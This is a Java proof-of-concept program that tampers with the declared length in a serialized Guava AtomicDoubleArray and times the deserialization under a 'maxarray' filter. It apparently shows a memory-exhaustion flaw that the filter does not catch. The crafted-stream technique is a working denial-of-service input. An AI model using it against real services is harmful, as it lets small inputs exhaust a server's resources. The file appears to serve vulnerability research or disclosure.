import com.google.common.util.concurrent.AtomicDoubleArray;
import java.io.*;

// Serializes a Guava AtomicDoubleArray of one element, changes the length it
// declares in its serialized form, and deserializes it under maxarray=1000.
// The stream holds one element whatever length it declares.
public class EagerAllocation {
    public static void main(String[] args) throws Exception {
        int declared = Integer.parseInt(args[0]);
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(b)) { out.writeObject(new AtomicDoubleArray(1)); }
        byte[] data = b.toByteArray();
        int at = -1;
        for (int i = 0; i + 6 <= data.length; i++)   // block data of 12 bytes: int length, double
            if (data[i] == 0x77 && data[i + 1] == 0x0C && data[i + 2] == 0 && data[i + 3] == 0 && data[i + 4] == 0 && data[i + 5] == 1) at = i + 2;
        for (int k = 0; k < 4; k++) data[at + k] = (byte) (declared >>> (24 - 8 * k));
        ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(data));
        in.setObjectInputFilter(ObjectInputFilter.Config.createFilter("maxarray=1000"));
        long t = System.nanoTime();
        try { in.readObject(); System.out.println("completed"); }
        catch (Throwable e) { System.out.println(data.length + " bytes, declared " + declared + ": " + e.getClass().getName() + " after " + (System.nanoTime() - t) / 1_000_000 + " ms"); }
    }
}
